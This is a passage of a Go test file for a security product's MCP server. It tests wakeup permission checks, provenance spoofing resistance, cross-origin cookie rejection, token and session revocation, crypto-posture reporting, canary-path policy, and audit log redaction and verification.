		t.Fatalf("delegator create include_mcp_token wakeup error: %s", text)
	}
	wakeupID, _ := asMap(t, result["wakeup"])["id"].(string)

	_, text, isErr = callTool(t, s, writeOnly, "upsert_wakeup", map[string]any{
		"id": wakeupID, "name": "hijacked", "target_type": "agent_webhook",
		"config": map[string]string{"url": ts.URL},
	})
	if !isErr || !strings.Contains(text, "forbidden:") {
		t.Errorf("alerts:write-only update token wakeup error = %q isError = %v", text, isErr)
	}
	stored, err = st.GetAgentWakeup(ctx, models.DefaultWorkspaceID, wakeupID)
	if err != nil {
		t.Fatalf("get token wakeup: %v", err)
	}
	if stored.Name != "token wakeup" {
		t.Errorf("forbidden update changed wakeup name to %q", stored.Name)
	}
	_, text, isErr = callTool(t, s, writeOnly, "test_wakeup", map[string]any{"id": wakeupID})
	if !isErr || !strings.Contains(text, "forbidden:") {
		t.Errorf("alerts:write-only test token wakeup error = %q isError = %v", text, isErr)
	}
	select {
	case payload := <-received:
		t.Fatalf("forbidden wakeup test delivered payload: %+v", payload)
	default:
	}

	declarativeID := "wkp_declarative"
	if err := st.UpsertAgentWakeup(ctx, models.AgentWakeup{
		ID: declarativeID, WorkspaceID: models.DefaultWorkspaceID, Name: "declarative wakeup",
		TargetType: models.WakeupTargetAgentWebhook, Enabled: true,
		Config: map[string]string{"url": ts.URL}, IncludeMCPToken: true,
		DelegatedByType: models.WakeupDelegatorDeclarative,
		DelegatedPerms:  models.ReadOnlyPermissions(),
		UpdatedAt:       time.Now().UTC(),
	}); err != nil {
		t.Fatalf("seed declarative wakeup: %v", err)
	}
	_, text, isErr = callTool(t, s, writeOnly, "upsert_wakeup", map[string]any{
		"id": declarativeID, "name": "hijacked", "target_type": "agent_webhook",
		"config": map[string]string{"url": ts.URL},
	})
	if !isErr || !strings.Contains(text, "forbidden:") {
		t.Errorf("alerts:write-only update declarative token wakeup error = %q isError = %v", text, isErr)
	}
	stored, err = st.GetAgentWakeup(ctx, models.DefaultWorkspaceID, declarativeID)
	if err != nil {
		t.Fatalf("get declarative wakeup: %v", err)
	}
	if stored.Name != "declarative wakeup" {
		t.Errorf("forbidden update changed declarative wakeup name to %q", stored.Name)
	}
	_, text, isErr = callTool(t, s, writeOnly, "test_wakeup", map[string]any{"id": declarativeID})
	if !isErr || !strings.Contains(text, "forbidden:") {
		t.Errorf("alerts:write-only test declarative token wakeup error = %q isError = %v", text, isErr)
	}
	select {
	case payload := <-received:
		t.Fatalf("forbidden declarative wakeup test delivered payload: %+v", payload)
	default:
	}

	result, text, isErr = callTool(t, s, delegator, "upsert_wakeup", map[string]any{
		"name": "spoof wakeup", "target_type": "agent_webhook", "include_mcp_token": true,
		"delegated_by_type": "declarative", "delegated_perms": models.ReadOnlyPermissions(),
		"delegated_by_user_id": "usr_spoof", "delegated_by_key_id": "key_spoof",
		"config": map[string]string{"url": ts.URL},
	})
	if isErr {
		t.Fatalf("create spoof wakeup error: %s", text)
	}
	spoofID, _ := asMap(t, result["wakeup"])["id"].(string)
	stored, err = st.GetAgentWakeup(ctx, models.DefaultWorkspaceID, spoofID)
	if err != nil {
		t.Fatalf("get spoof wakeup: %v", err)
	}
	if stored.DelegatedByType != models.WakeupDelegatorAPIKey || stored.DelegatedByKeyID == "" || stored.DelegatedByUserID != "" {
		t.Errorf("spoofed provenance persisted = %+v", stored)
	}

	if _, text, isErr = callTool(t, s, delegator, "upsert_wakeup", map[string]any{
		"id": declarativeID, "name": "declarative wakeup", "target_type": "agent_webhook", "include_mcp_token": true,
		"config": map[string]string{"url": ts.URL},
	}); isErr {
		t.Fatalf("delegator update declarative wakeup error: %s", text)
	}
	stored, err = st.GetAgentWakeup(ctx, models.DefaultWorkspaceID, declarativeID)
	if err != nil {
		t.Fatalf("get updated declarative wakeup: %v", err)
	}
	if stored.DelegatedByType != models.WakeupDelegatorAPIKey || stored.DelegatedByKeyID == "" {
		t.Errorf("declarative wakeup edit provenance = %+v, want caller api key provenance", stored)
	}
}

func TestMCPCookieCrossOriginRejected(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	ctx := context.Background()
	user, err := a.CreateUserWithPassword(ctx, models.DefaultWorkspaceID, "crossorigin@example.com", "supersecret", models.SystemRoleOwner)
	if err != nil {
		t.Fatalf("create user: %v", err)
	}
	role, err := st.GetWorkspaceRoleByName(ctx, models.DefaultWorkspaceID, models.SystemRoleOwner)
	if err != nil {
		t.Fatalf("get owner role: %v", err)
	}
	if err := st.UpsertWorkspaceMember(ctx, models.DefaultWorkspaceID, user.ID, role.ID); err != nil {
		t.Fatalf("upsert workspace member: %v", err)
	}
	sessionToken, err := a.CreateSessionToken(*user)
	if err != nil {
		t.Fatalf("create session token: %v", err)
	}
	body := []byte(`{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"list_wakeups","arguments":{}}}`)

	crossOrigin := func() *httptest.ResponseRecorder {
		req := httptest.NewRequest(http.MethodPost, "/mcp", bytes.NewReader(body))
		req.Header.Set("Cookie", auth.SessionCookieName+"="+sessionToken)
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("Sec-Fetch-Site", "same-site")
		rec := httptest.NewRecorder()
		s.ServeHTTP(rec, req)
		return rec
	}
	if rec := crossOrigin(); rec.Code != http.StatusForbidden {
		t.Fatalf("cross-origin cookie MCP status = %d, want %d, body %s", rec.Code, http.StatusForbidden, rec.Body.String())
	}
	if rec := mcpRequestWithCookie(t, s, sessionToken, body); rec.Code != http.StatusOK {
		t.Fatalf("same-origin cookie MCP status = %d, want %d, body %s", rec.Code, http.StatusOK, rec.Body.String())
	}

	apiKey := createKey(t, a, "same-site-bearer", auth.ScopeRead)
	req := httptest.NewRequest(http.MethodPost, "/mcp", bytes.NewReader(body))
	req.Header.Set("Authorization", "Bearer "+apiKey)
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Sec-Fetch-Site", "same-site")
	rec := httptest.NewRecorder()
	s.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("same-site bearer MCP status = %d, want %d, body %s", rec.Code, http.StatusOK, rec.Body.String())
	}
}

func TestWakeupMCPTokenLiveDelegatorRecheck(t *testing.T) {
	t.Parallel()
	scopes := append([]string{models.PermAlertsWrite}, models.ReadOnlyPermissions()...)

	t.Run("api key deleted", func(t *testing.T) {
		s, st, a := newTestServer(t)
		s.wakeups = wakeups.NewDispatcher(st, a, nil)
		_ = s.wakeups.SetCanonicalBaseURL(s.baseURL)
		ctx := context.Background()
		host, _ := seedHost(t, st)
		c, finding := seedActiveCaseForWakeup(t, st, host)
		ts, received, headers := newWakeupTargetWithHeaders(t)
		delegator := createKey(t, a, "wakeup-delegator", scopes...)
		key, err := st.GetAPIKeyByHash(ctx, a.HashToken(delegator))
		if err != nil {
			t.Fatalf("get delegator key: %v", err)
		}
		result, text, isErr := callTool(t, s, delegator, "upsert_wakeup", map[string]any{
			"name": "token wakeup", "target_type": "agent_webhook", "include_mcp_token": true,
			"cooldown_minutes": 0,
			"config":           map[string]string{"url": ts.URL},
		})
		if isErr {
			t.Fatalf("create include_mcp_token wakeup error: %s", text)
		}
		_ = asMap(t, result["wakeup"])["id"]
		events := s.wakeups.DispatchCase(ctx, host.WorkspaceID, host, c, &finding, models.WakeupEventFindingOpened, s.baseURL)
		if len(events) != 1 || events[0].Status != "sent" {
			t.Fatalf("DispatchCase before revocation = %+v", events)
		}
		<-received
		token := (<-headers).Get("X-Vulnfrog-MCP-Token")
		if err := st.DeleteAPIKey(ctx, models.DefaultWorkspaceID, key.ID); err != nil {
			t.Fatalf("delete delegator api key: %v", err)
		}
		// Existing minted case token must immediately fail live revalidation.
		readReq := []byte(`{"jsonrpc":"2.0","id":1,"method":"resources/read","params":{"uri":"vulnfrog://cases/` + c.ID + `"}}`)
		if rec := mcpBearerRequest(t, s, token, readReq); rec.Code != http.StatusUnauthorized {
			t.Errorf("revoked delegator token status = %d, want 401", rec.Code)
		}
		// Subsequent dispatch must fail minting and deliver nothing.
		events = s.wakeups.DispatchCase(ctx, host.WorkspaceID, host, c, &finding, models.WakeupEventFindingOpened, s.baseURL)
		if len(events) != 1 || events[0].Status != "failed" || !strings.Contains(events[0].Error, "delegator api key not found") {
			t.Errorf("DispatchCase after delegator key deletion = %+v", events)
		}
		select {
		case payload := <-received:
			t.Fatalf("wakeup delivered after delegator key deletion: %+v", payload)
		default:
		}
	})

	t.Run("workspace membership removed", func(t *testing.T) {
		s, st, a := newTestServer(t)
		s.wakeups = wakeups.NewDispatcher(st, a, nil)
		_ = s.wakeups.SetCanonicalBaseURL(s.baseURL)
		ctx := context.Background()
		host, _ := seedHost(t, st)
		c, finding := seedActiveCaseForWakeup(t, st, host)
		ts, received, headers := newWakeupTargetWithHeaders(t)
		user, err := a.CreateUserWithPassword(ctx, models.DefaultWorkspaceID, "delegator@example.com", "supersecret", models.SystemRoleAdmin)
		if err != nil {
			t.Fatalf("create user: %v", err)
		}
		role, err := st.GetWorkspaceRoleByName(ctx, models.DefaultWorkspaceID, models.SystemRoleAdmin)
		if err != nil {
			t.Fatalf("get admin role: %v", err)
		}
		if err := st.UpsertWorkspaceMember(ctx, models.DefaultWorkspaceID, user.ID, role.ID); err != nil {
			t.Fatalf("upsert workspace member: %v", err)
		}
		session, err := a.CreateSessionToken(*user)
		if err != nil {
			t.Fatalf("create session token: %v", err)
		}
		result, text, isErr := callToolWithSession(t, s, session, "upsert_wakeup", map[string]any{
			"name": "token wakeup", "target_type": "agent_webhook", "include_mcp_token": true,
			"cooldown_minutes": 0,
			"config":           map[string]string{"url": ts.URL},
		})
		if isErr {
			t.Fatalf("create include_mcp_token wakeup error: %s", text)
		}
		_ = asMap(t, result["wakeup"])["id"]
		events := s.wakeups.DispatchCase(ctx, host.WorkspaceID, host, c, &finding, models.WakeupEventFindingOpened, s.baseURL)
		if len(events) != 1 || events[0].Status != "sent" {
			t.Fatalf("DispatchCase before membership removal = %+v", events)
		}
		<-received
		token := (<-headers).Get("X-Vulnfrog-MCP-Token")
		if err := st.DeleteWorkspaceMember(ctx, models.DefaultWorkspaceID, user.ID); err != nil {
			t.Fatalf("delete workspace member: %v", err)
		}
		readReq := []byte(`{"jsonrpc":"2.0","id":1,"method":"resources/read","params":{"uri":"vulnfrog://cases/` + c.ID + `"}}`)
		if rec := mcpBearerRequest(t, s, token, readReq); rec.Code != http.StatusUnauthorized {
			t.Errorf("removed member token status = %d, want 401", rec.Code)
		}
		events = s.wakeups.DispatchCase(ctx, host.WorkspaceID, host, c, &finding, models.WakeupEventFindingOpened, s.baseURL)
		if len(events) != 1 || events[0].Status != "failed" || !strings.Contains(events[0].Error, "delegator is not a workspace member") {
			t.Errorf("DispatchCase after membership removal = %+v", events)
		}
		select {
		case payload := <-received:
			t.Fatalf("wakeup delivered after membership removal: %+v", payload)
		default:
		}
	})
}

func TestMCPSessionRevocationAfterLogout(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	ctx := context.Background()
	user, err := a.CreateUserWithPassword(ctx, models.DefaultWorkspaceID, "session@example.com", "supersecret", models.SystemRoleOwner)
	if err != nil {
		t.Fatalf("create user: %v", err)
	}
	role, err := st.GetWorkspaceRoleByName(ctx, models.DefaultWorkspaceID, models.SystemRoleOwner)
	if err != nil {
		t.Fatalf("get owner role: %v", err)
	}
	if err := st.UpsertWorkspaceMember(ctx, models.DefaultWorkspaceID, user.ID, role.ID); err != nil {
		t.Fatalf("upsert workspace member: %v", err)
	}
	sessionToken, err := a.CreateSessionToken(*user)
	if err != nil {
		t.Fatalf("create session token: %v", err)
	}
	body := []byte(`{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"list_wakeups","arguments":{}}}`)
	rec := mcpRequestWithCookie(t, s, sessionToken, body)
	if rec.Code != http.StatusOK {
		t.Fatalf("MCP with session cookie status = %d, body %s", rec.Code, rec.Body.String())
	}
	if err := a.RevokeSessionToken(ctx, sessionToken); err != nil {
		t.Fatalf("revoke session token: %v", err)
	}
	replay := mcpRequestWithCookie(t, s, sessionToken, body)
	if replay.Code != http.StatusUnauthorized {
		t.Fatalf("replayed revoked session cookie status = %d, want %d, body %s", replay.Code, http.StatusUnauthorized, replay.Body.String())
	}
}

func TestGetCryptoPosture(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	ctx := context.Background()
	now := time.Now().UTC().Truncate(time.Second)

	seed := func(id, hostname string, facts models.SnapshotFacts) {
		host := models.Host{
			ID: id, WorkspaceID: models.DefaultWorkspaceID, Hostname: hostname,
			Status: models.HostStatusOnline, CreatedAt: now,
		}
		if err := st.UpsertHost(ctx, host); err != nil {
			t.Fatalf("seed crypto host: %v", err)
		}
		snap := models.Snapshot{
			ID: "snap_" + id, WorkspaceID: models.DefaultWorkspaceID, HostID: id,
			CollectedAt: now, Facts: facts,
		}
		if err := st.CreateSnapshot(ctx, snap); err != nil {
			t.Fatalf("seed crypto snapshot: %v", err)
		}
		host.LatestSnapshotID = snap.ID
		host.LastSnapshotAt = &snap.CollectedAt
		if err := st.UpsertHost(ctx, host); err != nil {
			t.Fatalf("update crypto host: %v", err)
		}
	}
	seed("hst_legacy", "web-legacy", models.SnapshotFacts{
		Host: models.HostMetadata{Hostname: "web-legacy"},
		TLSCerts: []models.TLSCertInfo{{
			Source: "probe", Target: "web-legacy:443", TLSVersion: "TLS 1.0", KeyExchange: "RSA",
			PublicKeyAlgo: "RSA", PublicKeyBits: 1024, SignatureAlgo: "SHA1-RSA",
		}},
		Compliance: &models.CompliancePosture{
			FIPSEnabled: true, CryptoPolicy: "FIPS",
			SSHKexAlgorithms: []string{"diffie-hellman-group14-sha1"},
		},
	})
	seed("hst_modern", "web-modern", models.SnapshotFacts{
		Host: models.HostMetadata{Hostname: "web-modern"},
		TLSCerts: []models.TLSCertInfo{{
			Source: "probe", Target: "web-modern:443", TLSVersion: "TLS 1.3", KeyExchange: "X25519MLKEM768",
			PQCKeyExchange: true, PublicKeyAlgo: "ECDSA", PublicKeyBits: 256, SignatureAlgo: "SHA256-ECDSA",
		}},
		Compliance: &models.CompliancePosture{
			SSHKexAlgorithms: []string{"mlkem768x25519-sha256"}, SSHPQCKex: true,
		},
	})

	complianceReader := createKey(t, a, "compliance-reader", models.PermComplianceRead)
	result, text, isErr := callTool(t, s, complianceReader, "get_crypto_posture", map[string]any{})
	if isErr {
		t.Fatalf("get_crypto_posture error: %s", text)
	}
	hosts := asSlice(t, result["hosts"])
	if len(hosts) != 2 || asMap(t, hosts[0])["hostname"] != "web-legacy" || asMap(t, hosts[1])["hostname"] != "web-modern" {
		t.Fatalf("crypto hosts = %+v", hosts)
	}
	if result["tls_legacy_count"] != float64(1) || result["weak_cert_count"] != float64(1) {
		t.Errorf("crypto legacy/weak counts = %v/%v", result["tls_legacy_count"], result["weak_cert_count"])
	}
	if result["pqc_readiness_pct"] != float64(50) {
		t.Errorf("pqc_readiness_pct = %v, want 50", result["pqc_readiness_pct"])
	}
	checkMetric := func(res map[string]any, name string, wantReady, wantAssessed, wantUnknown int, wantPct any) {
		t.Helper()
		metric, ok := res[name].(map[string]any)
		if !ok {
			t.Fatalf("%s = %#v, want object", name, res[name])
		}
		if metric["ready"] != float64(wantReady) || metric["assessed"] != float64(wantAssessed) || metric["unknown"] != float64(wantUnknown) {
			t.Errorf("%s counts = %v/%v/%v, want %d/%d/%d", name, metric["ready"], metric["assessed"], metric["unknown"], wantReady, wantAssessed, wantUnknown)
		}
		pct, present := metric["pct"]
		if !present {
			t.Errorf("%s missing pct key", name)
		}
		if wantPct == nil {
			if pct != nil {
				t.Errorf("%s pct = %v, want null", name, pct)
			}
		} else if pct != wantPct {
			t.Errorf("%s pct = %v, want %v", name, pct, wantPct)
		}
	}
	checkMetric(result, "kex_ready", 1, 2, 0, float64(50))
	checkMetric(result, "signature_ready", 0, 2, 0, float64(0))
	checkMetric(result, "library_ready", 0, 0, 2, nil)
	legacyHost, modernHost := asMap(t, hosts[0]), asMap(t, hosts[1])
	if legacyHost["kex_ready"] != false || legacyHost["signature_ready"] != false || legacyHost["library_ready"] != nil {
		t.Errorf("web-legacy readiness = kex %v sig %v lib %v", legacyHost["kex_ready"], legacyHost["signature_ready"], legacyHost["library_ready"])
	}
	if modernHost["kex_ready"] != true || modernHost["signature_ready"] != false || modernHost["library_ready"] != nil {
		t.Errorf("web-modern readiness = kex %v sig %v lib %v", modernHost["kex_ready"], modernHost["signature_ready"], modernHost["library_ready"])
	}
	versions := asMap(t, result["tls_version_counts"])
	if versions["TLS 1.0"] != float64(1) || versions["TLS 1.3"] != float64(1) {
		t.Errorf("tls_version_counts = %+v", versions)
	}
	endpoints := asSlice(t, result["endpoints"])
	if len(endpoints) != 2 || asMap(t, endpoints[0])["legacy_tls"] != true {
		t.Errorf("crypto endpoints = %+v", endpoints)
	}

	result, text, isErr = callTool(t, s, complianceReader, "get_crypto_posture", map[string]any{"host": "web-modern"})
	if isErr {
		t.Fatalf("get_crypto_posture hostname filter error: %s", text)
	}
	hosts = asSlice(t, result["hosts"])
	if len(hosts) != 1 || asMap(t, hosts[0])["host_id"] != "hst_modern" {
		t.Fatalf("filtered crypto hosts = %+v", hosts)
	}
	if result["pqc_readiness_pct"] != float64(100) {
		t.Errorf("filtered pqc_readiness_pct = %v, want 100", result["pqc_readiness_pct"])
	}
	checkMetric(result, "kex_ready", 1, 1, 0, float64(100))
	checkMetric(result, "library_ready", 0, 0, 1, nil)

	hostsReader := createKey(t, a, "hosts-reader", models.PermHostsRead)
	result, text, isErr = callTool(t, s, hostsReader, "get_crypto_posture", map[string]any{"host": "hst_legacy"})
	if isErr {
		t.Fatalf("get_crypto_posture hosts:read error: %s", text)
	}
	if hosts := asSlice(t, result["hosts"]); len(hosts) != 1 || asMap(t, hosts[0])["host_id"] != "hst_legacy" {
		t.Errorf("host-filtered crypto hosts = %+v", hosts)
	}

	denied := createKey(t, a, "findings-reader", models.PermFindingsRead)
	_, text, isErr = callTool(t, s, denied, "get_crypto_posture", map[string]any{})
	if !isErr || text != "forbidden: missing permission compliance:read or hosts:read" {
		t.Errorf("get_crypto_posture denied error = %q isError = %v", text, isErr)
	}
}

func TestUpdatePolicyTriageAndCanary(t *testing.T) {
	t.Parallel()
	s, _, a := newTestServer(t)
	token := createKey(t, a, "writer", auth.ScopeRead, auth.ScopeWrite)

	result, text, isErr := callTool(t, s, token, "update_policy", map[string]any{
		"default_triage_prompt": "  Investigate exploitability first.  ",
		"canary_paths":          []string{" /etc/vulnfrog-canary ", "", "/etc/vulnfrog-canary", "/opt/traps/"},
	})
	if isErr {
		t.Fatalf("update_policy error: %s", text)
	}
	policy := asMap(t, result["policy"])
	if policy["default_triage_prompt"] != "Investigate exploitability first." {
		t.Errorf("default_triage_prompt = %q", policy["default_triage_prompt"])
	}
	wantCanaries := []string{"/etc/vulnfrog-canary", "/opt/traps"}
	gotCanaries := asStrings(t, policy["canary_paths"])
	if len(gotCanaries) != len(wantCanaries) {
		t.Fatalf("canary_paths = %v, want %v", gotCanaries, wantCanaries)
	}
	for i, want := range wantCanaries {
		if gotCanaries[i] != want {
			t.Errorf("canary_paths[%d] = %q, want %q", i, gotCanaries[i], want)
		}
	}

	result, text, isErr = callTool(t, s, token, "get_policy", map[string]any{})
	if isErr {
		t.Fatalf("get_policy error: %s", text)
	}
	stored := asMap(t, result["policy"])
	if stored["default_triage_prompt"] != "Investigate exploitability first." {
		t.Errorf("stored default_triage_prompt = %q", stored["default_triage_prompt"])
	}
	if storedCanaries := asStrings(t, stored["canary_paths"]); len(storedCanaries) != len(wantCanaries) {
		t.Errorf("stored canary_paths = %v", storedCanaries)
	}

	fresh, _, freshAuth := newTestServer(t)
	freshToken := createKey(t, freshAuth, "reader", auth.ScopeRead)
	result, text, isErr = callTool(t, fresh, freshToken, "get_policy", map[string]any{})
	if isErr {
		t.Fatalf("fresh get_policy error: %s", text)
	}
	if canaries := asSlice(t, asMap(t, result["policy"])["canary_paths"]); len(canaries) != 0 {
		t.Errorf("default canary_paths = %v, want empty slice", canaries)
	}
}

func TestWakeupRepeatMode(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	ctx := context.Background()
	writer := createKey(t, a, "wakeup-writer", models.PermAlertsRead, models.PermAlertsWrite)
	config := map[string]string{"url": "https://hooks.example.com/wake"}

	result, text, isErr := callTool(t, s, writer, "upsert_wakeup", map[string]any{
		"name": "fire-once", "target_type": "agent_webhook", "repeat_mode": "once", "config": config,
	})
	if isErr {
		t.Fatalf("upsert_wakeup error: %s", text)
	}
	wakeup := asMap(t, result["wakeup"])
	if wakeup["repeat_mode"] != models.WakeupRepeatOnce {
		t.Errorf("repeat_mode = %v, want once", wakeup["repeat_mode"])
	}
	wakeupID, _ := wakeup["id"].(string)
	if wakeupID == "" {
		t.Fatal("upsert_wakeup returned empty id")
	}

	result, text, isErr = callTool(t, s, writer, "upsert_wakeup", map[string]any{
		"id": wakeupID, "name": "fire-once v2", "target_type": "agent_webhook", "config": config,
	})
	if isErr {
		t.Fatalf("update wakeup error: %s", text)
	}
	if got := asMap(t, result["wakeup"])["repeat_mode"]; got != models.WakeupRepeatOnce {
		t.Errorf("preserved repeat_mode = %v, want once", got)
	}
	stored, err := st.GetAgentWakeup(ctx, models.DefaultWorkspaceID, wakeupID)
	if err != nil {
		t.Fatalf("get wakeup: %v", err)
	}
	if stored.RepeatMode != models.WakeupRepeatOnce {
		t.Errorf("stored repeat_mode = %q, want once", stored.RepeatMode)
	}

	result, text, isErr = callTool(t, s, writer, "upsert_wakeup", map[string]any{
		"id": wakeupID, "name": "fire-once v3", "target_type": "agent_webhook", "repeat_mode": "cooldown", "config": config,
	})
	if isErr {
		t.Fatalf("update wakeup repeat_mode error: %s", text)
	}
	if got := asMap(t, result["wakeup"])["repeat_mode"]; got != models.WakeupRepeatCooldown {
		t.Errorf("updated repeat_mode = %v, want cooldown", got)
	}

	_, text, isErr = callTool(t, s, writer, "upsert_wakeup", map[string]any{
		"id": wakeupID, "name": "fire-once v4", "target_type": "agent_webhook", "repeat_mode": "always", "config": config,
	})
	if !isErr || !strings.Contains(text, "invalid repeat_mode") {
		t.Errorf("invalid repeat_mode error = %q isError = %v", text, isErr)
	}
}

func TestQueryAuditLog(t *testing.T) {
	t.Parallel()
	ls, err := logstore.NewParquetStore(t.TempDir())
	if err != nil {
		t.Fatalf("open parquet log store: %v", err)
	}
	t.Cleanup(func() {
		_ = ls.Close()
	})

	s, st, a := newTestServerWithLogStore(t, ls)
	_, finding := seedHost(t, st)
	writer := createKey(t, a, "auditor", auth.ScopeRead, auth.ScopeWrite)
	reader := createKey(t, a, "audit-reader", models.PermLogsRead)

	const wakeupSecret = "wakeup-token-secret-audit-42"
	if _, text, isErr := callTool(t, s, writer, "update_policy", map[string]any{
		"default_triage_prompt": "triage everything",
		"canary_paths":          []string{"/etc/vulnfrog-canary"},
	}); isErr {
		t.Fatalf("update_policy error: %s", text)
	}
	if _, text, isErr := callTool(t, s, writer, "upsert_wakeup", map[string]any{
		"name": "audit webhook", "target_type": "agent_webhook", "repeat_mode": "once",
		"config": map[string]string{"url": "https://hooks.example.com/audit", "token": wakeupSecret},
	}); isErr {
		t.Fatalf("upsert_wakeup error: %s", text)
	}
	result, text, isErr := callTool(t, s, writer, "create_enrollment_token", map[string]any{"label": "audit-host"})
	if isErr {
		t.Fatalf("create_enrollment_token error: %s", text)
	}
	rawToken, _ := result["raw_token"].(string)
	if rawToken == "" {
		t.Fatal("create_enrollment_token returned empty raw token")
	}
	if _, text, isErr := callTool(t, s, writer, "suppress_finding", map[string]any{
		"fingerprint": finding.Fingerprint, "reason": "accepted risk",
	}); isErr {
		t.Fatalf("suppress_finding error: %s", text)
	}

	result, text, isErr = callTool(t, s, reader, "query_audit_log", map[string]any{})
	if isErr {
		t.Fatalf("query_audit_log error: %s", text)
	}
	if result["total"] != float64(4) {
		t.Errorf("audit total = %v, want 4", result["total"])
	}
	events := asSlice(t, result["events"])
	if len(events) != 4 {
		t.Fatalf("audit event count = %d, want 4", len(events))
	}
	for _, raw := range events {
		event := asMap(t, raw)
		fields := asMap(t, event["fields"])
		if event["source"] != "audit" || event["process"] != "mcp" || event["hostname"] != "server" {
			t.Errorf("audit event envelope = %+v", event)
		}
		if event["severity"] != string(models.SeverityInfo) || fields["transport"] != "mcp" {
			t.Errorf("audit event metadata = %+v", event)
		}
	}
	if strings.Contains(text, wakeupSecret) || strings.Contains(text, rawToken) {
		t.Errorf("audit query leaked a secret: %s", text)
	}
	for _, action := range []string{"policy.update", "wakeup.upsert", "enrollment_token.create", "finding.suppress"} {
		if strings.Count(text, action) < 1 {
			t.Errorf("audit query missing action %q", action)
		}
	}

	result, text, isErr = callTool(t, s, reader, "query_audit_log", map[string]any{"action": "policy.update"})
	if isErr {
		t.Fatalf("query_audit_log action filter error: %s", text)
	}
	events = asSlice(t, result["events"])
	if len(events) != 1 {
		t.Fatalf("policy.update events = %d, want 1", len(events))
	}
	event := asMap(t, events[0])
	fields := asMap(t, event["fields"])
	if event["category"] != "policy.update" || event["actor"] != "auditor" {
		t.Errorf("policy.update event = %+v", event)
	}
	if fields["resource_type"] != "policy" || fields["resource_id"] != models.DefaultWorkspaceID || fields["outcome"] != "success" {
		t.Errorf("policy.update fields = %+v", fields)
	}
	if fields["actor_type"] != string(auth.PrincipalAPIKey) || fields["actor_id"] == "" {
		t.Errorf("policy.update actor fields = %+v", fields)
	}

	result, text, isErr = callTool(t, s, reader, "query_audit_log", map[string]any{"actor": "auditor"})
	if isErr {
		t.Fatalf("query_audit_log actor filter error: %s", text)
	}
	if events := asSlice(t, result["events"]); len(events) != 4 {
		t.Errorf("actor-filtered events = %d, want 4", len(events))
	}

	result, text, isErr = callTool(t, s, reader, "query_audit_log", map[string]any{"limit": 1})
	if isErr {
		t.Fatalf("query_audit_log limit error: %s", text)
	}
	if events := asSlice(t, result["events"]); len(events) != 1 {
		t.Errorf("limited audit events = %d, want 1", len(events))
	}
	if result["total"] != float64(4) {
		t.Errorf("limited audit total = %v, want 4", result["total"])
	}
	if stats := asMap(t, result["stats"]); stats["driver"] != logstore.DriverParquet {
		t.Errorf("audit stats driver = %v, want %s", stats["driver"], logstore.DriverParquet)
	}

	_, text, isErr = callTool(t, s, reader, "query_audit_log", map[string]any{"since": "bogus"})
	if !isErr || !strings.Contains(text, "invalid since") {
		t.Errorf("invalid audit since error = %q isError = %v", text, isErr)
	}

	_, text, isErr = callTool(t, s, writer, "update_policy", map[string]any{"cert_warn_days": 10})
	if isErr {
		t.Fatalf("second update_policy error: %s", text)
	}

	denied := createKey(t, a, "findings-reader", models.PermFindingsRead)
	_, text, isErr = callTool(t, s, denied, "query_audit_log", map[string]any{})
	if !isErr || text != "forbidden: missing permission logs:read" {
		t.Errorf("query_audit_log denied error = %q isError = %v", text, isErr)
	}

	noStore, _, noStoreAuth := newTestServer(t)
	noStoreToken := createKey(t, noStoreAuth, "audit-reader", models.PermLogsRead)
	result, text, isErr = callTool(t, noStore, noStoreToken, "query_audit_log", map[string]any{})
	if isErr {
		t.Fatalf("query_audit_log without store error: %s", text)
	}
	if events := asSlice(t, result["events"]); len(events) != 0 {
		t.Errorf("no-store audit event count = %d, want 0", len(events))
	}
	if stats := asMap(t, result["stats"]); stats["driver"] != "none" {
		t.Errorf("no-store audit driver = %v, want none", stats["driver"])
	}
}

func TestVerifyAuditLog(t *testing.T) {
	t.Parallel()
	ls, err := logstore.NewParquetStore(t.TempDir())
	if err != nil {
		t.Fatalf("open parquet log store: %v", err)
	}
	t.Cleanup(func() { _ = ls.Close() })

	s, st, a := newTestServerWithLogStore(t, ls)
	ctx := context.Background()
	if err := st.EnsureWorkspace(ctx, models.Workspace{ID: "ws_other", Name: "Other", CreatedAt: time.Now().UTC()}); err != nil {
		t.Fatalf("ensure workspace: %v", err)
	}
	writer := createKey(t, a, "verify-writer", auth.ScopeRead, auth.ScopeWrite)
	reader := createKey(t, a, "verify-reader", models.PermLogsRead)
	denied := createKey(t, a, "verify-denied", models.PermFindingsRead)

	if _, text, isErr := callTool(t, s, writer, "update_policy", map[string]any{"default_triage_prompt": "verify chain"}); isErr {
		t.Fatalf("update_policy error: %s", text)
	}

	result, text, isErr := callTool(t, s, reader, "verify_audit_log", map[string]any{})
	if isErr {
		t.Fatalf("verify_audit_log error: %s", text)
	}
	if result["valid"] != true || result["status"] != models.AuditVerifyStatusValid {
		t.Fatalf("verify result = %+v", result)
	}
	if result["verified_count"].(float64) < 1 || result["head_seq"].(float64) < 1 {
		t.Fatalf("verify counts = %+v", result)
	}
	if result["workspace_id"] != models.DefaultWorkspaceID || result["log_driver"] != logstore.DriverParquet {
		t.Fatalf("verify metadata = %+v", result)
	}
	cp := asMap(t, result["checkpoint"])
	cpSeq := cp["seq"].(float64)
	cpHash, _ := cp["head_hash"].(string)
	if cpSeq < 1 || len(cpHash) != 64 || cp["workspace_id"] != models.DefaultWorkspaceID {
		t.Fatalf("checkpoint = %+v", cp)
	}

	checkpointStr := fmt.Sprintf("%d:%s", int64(cpSeq), cpHash)
	result, text, isErr = callTool(t, s, reader, "verify_audit_log", map[string]any{"checkpoint": checkpointStr})
	if isErr {
		t.Fatalf("verify_audit_log checkpoint error: %s", text)
	}
	if result["valid"] != true || result["checkpoint_verified"] != true {
		t.Fatalf("checkpoint verification = %+v", result)
	}
	result, text, isErr = callTool(t, s, reader, "verify_audit_log", map[string]any{
		"checkpoint_seq": int64(cpSeq), "checkpoint_hash": cpHash,
	})
	if isErr {
		t.Fatalf("verify_audit_log checkpoint_seq/hash error: %s", text)
	}
	if result["valid"] != true || result["checkpoint_verified"] != true {
		t.Fatalf("checkpoint_seq/hash verification = %+v", result)
	}

	badHash := strings.Repeat("0", 64)
